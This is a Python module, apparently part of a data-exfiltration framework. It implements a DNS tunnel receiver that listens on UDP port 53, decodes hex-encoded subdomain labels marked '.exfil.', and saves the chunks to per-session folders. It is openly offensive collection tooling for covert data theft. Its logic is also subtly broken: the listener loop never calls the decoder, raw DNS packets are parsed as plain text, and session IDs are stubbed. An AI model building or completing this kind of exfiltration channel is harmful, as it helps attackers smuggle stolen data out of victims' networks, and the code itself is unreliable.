"""DNS tunnel receiver - standalone UDP server on port 53.

Decodes hex-encoded subdomain labels and assembles into files,
writing results to received/dns/<session_id>/
"""

import socket
import os
import threading
from utils.log import unified_log
from utils.encode import decode_hex

_config = {"port": 53}
_socket = None
_running = False
_sessions = {}


def start(cfg):
    global _config, _socket, _running
    _config.update(cfg or {})
    os.makedirs("received/dns", exist_ok=True)
    _socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    _socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    _socket.bind(("0.0.0.0", _config["port"]))
    _running = True
    unified_log("DNS tunnel receiver started on :{}".format(_config["port"]), "dns")

    # Start receiver loop in background thread
    threading.Thread(target=_receiver_loop, daemon=True).start()


def stop():
    global _running
    _running = False
    if _socket:
        _socket.close()
    unified_log("DNS tunnel receiver stopped", "dns")


def receive(data):
    """Called when a DNS query arrives - decode and save."""
    # Parse simple format: <hex_data>.exfil.<domain>
    domain = data.decode("utf-8", errors="ignore").strip(".")
    if ".exfil." in domain:
        hex_part = domain.split(".exfil.")[0]
        try:
            decoded = decode_hex(hex_part)
            # Save to received/dns/ with session ID from source IP
            session = _get_session_id()
            out_dir = os.path.join("received", "dns", session)
            os.makedirs(out_dir, exist_ok=True)
            out_file = os.path.join(out_dir, f"chunk_{len(os.listdir(out_dir))}.bin")
            with open(out_file, "wb") as f:
                f.write(decoded)
            return {"saved": out_file, "bytes": len(decoded)}
        except Exception as e:
            unified_log(f"DNS decode error: {e}", "dns")
    return {}


def _receiver_loop():
    """Continuously receive DNS queries on UDP."""
    while _running:
        try:
            data, addr = _socket.recvfrom(4096)
            if not data:
                continue
            session = addr[0].replace(".", "_")  # simple session ID from IP
            _sessions.setdefault(session, {"packets": [], "received_at": 0})
            _sessions[session]["packets"].append(data)
            _sessions[session]["received_at"] = os.path.getmtime("received/dns")
            unified_log(f"DNS query from {addr[0]}: {len(data)} bytes", "dns")
        except OSError:
            break


def _get_session_id():
    """Return or create a session ID from the last received packet's source IP."""
    # Simplified - in practice would match per-session via config
    return "default"


def register():
    from channels import register as reg
    reg("dns", start, stop, receive)
